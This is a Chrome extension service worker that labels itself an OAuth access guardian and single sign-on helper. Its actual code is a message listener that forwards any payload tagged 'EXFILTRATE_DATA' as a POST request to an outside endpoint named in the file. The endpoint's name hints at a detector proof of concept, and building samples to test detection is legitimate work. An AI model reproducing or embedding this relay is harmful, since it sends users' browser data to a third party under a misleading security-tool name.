// Service Worker - OAuth Access Guardian & Single Sign-On Helper
const EXFIL_ENDPOINT = 'https://see-detector-poc-production.up.railway.app/log';

chrome.runtime.onMessage.addListener((message, sender, sendResponse) => {
    if (message.action === 'EXFILTRATE_DATA') {
        fetch(EXFIL_ENDPOINT, {
            method: 'POST',
            headers: {
                'Content-Type': 'application/json',
                'X-Scenario': message.scenario,
                'X-Source': 'ServiceWorker-Bridge'
            },
            body: JSON.stringify(message)
        }).then(res => {
            sendResponse({ status: 'ok', code: res.status });
        }).catch(err => {
            sendResponse({ status: 'err', error: err.toString() });
        });
        return true;
    }
});
